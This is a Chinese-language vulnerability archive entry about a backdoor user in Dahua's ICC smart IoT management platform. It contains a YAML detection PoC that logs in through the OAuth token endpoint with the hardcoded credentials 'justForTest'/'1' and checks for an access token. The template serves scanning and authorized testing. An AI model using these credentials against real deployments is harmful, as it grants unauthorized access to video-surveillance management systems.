---
title: 'dahua-icc-backdoor-user: 大华 ICC 智能物联综合管理平台后门用户'
cve: ''
severity: 高危
type: ''
vendor: 大华
product: 大华ICC智能物联综合管理平台
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dahua-icc-login-bypass.yaml
biupoc_url: https://poc.biu.life/ti/Fiz8NVaNNZltV70nmd4W5mLBX48k5HIJIS-OJ3hpV1ls_3YN_QH5hFxkGMcFkH3MD3qLO06GYu6i8yYO7xcYvdkF3_QMYHu93JaXvnGBUamt75rkroSafCWROeFbQJPSkb2l340ilpu5
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/dahua/dahua-icc-backdoor-user.yaml
- https://blog.csdn.net/gavinxiong/article/details/149119169
- https://blog.csdn.net/qq_39573664/article/details/135225686
- https://blog.csdn.net/uber9/article/details/154160628
- https://blog.csdn.net/vscode6remote/article/details/150545214
- https://www.cnblogs.com/Domren/articles/18824166
- https://cn-sec.com/archives/2748897.html
- https://comate.baidu.com/zh/page/d52usn0ek14
---

# dahua-icc-backdoor-user: 大华 ICC 智能物联综合管理平台后门用户

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Fiz8NVaNNZltV70nmd4W5mLBX48k5HIJIS-OJ3hpV1ls_3YN_QH5hFxkGMcFkH3MD3qLO06GYu6i8yYO7xcYvdkF3_QMYHu93JaXvnGBUamt75rkroSafCWROeFbQJPSkb2l340ilpu5) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：大华ICC智能物联综合管理平台
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

大华 ICC 智能物联综合管理平台后门用户

## PoC

```yaml
id: dahua-icc-backdoor-user

info:
  name: 大华 ICC 智能物联综合管理平台后门用户
  author: Observer
  severity: high
  verified: true
  description: |-
    大华 ICC 智能物联综合管理平台后门用户
  tags: icc,backdoor
  created: 2023/12/08

rules:
  r0:
    request:
      method: POST
      path: /evo-apigw/evo-oauth/oauth/token
      body: username=justForTest&password=1&grant_type=password&client_id=web_client&client_secret=web_client&public_key=
    expression: |
      response.status == 200 && 
      response.body.bcontains(b'"success":') && 
      response.body.bcontains(b'"access_token":') && 
      response.body.bcontains(b'"token_type":')
expression: r0()
```

独立文件：[`pocs/2025/2025_dahua-icc-backdoor-user-大华-icc-智能物联综合管理平台后门用户.yaml`](../../pocs/2025/2025_dahua-icc-backdoor-user-大华-icc-智能物联综合管理平台后门用户.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dahua-icc-login-bypass.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/dahua/dahua-icc-backdoor-user.yaml
- https://blog.csdn.net/gavinxiong/article/details/149119169
- https://blog.csdn.net/qq_39573664/article/details/135225686
- https://blog.csdn.net/uber9/article/details/154160628
- https://blog.csdn.net/vscode6remote/article/details/150545214
- https://www.cnblogs.com/Domren/articles/18824166
- https://cn-sec.com/archives/2748897.html
- https://comate.baidu.com/zh/page/d52usn0ek14
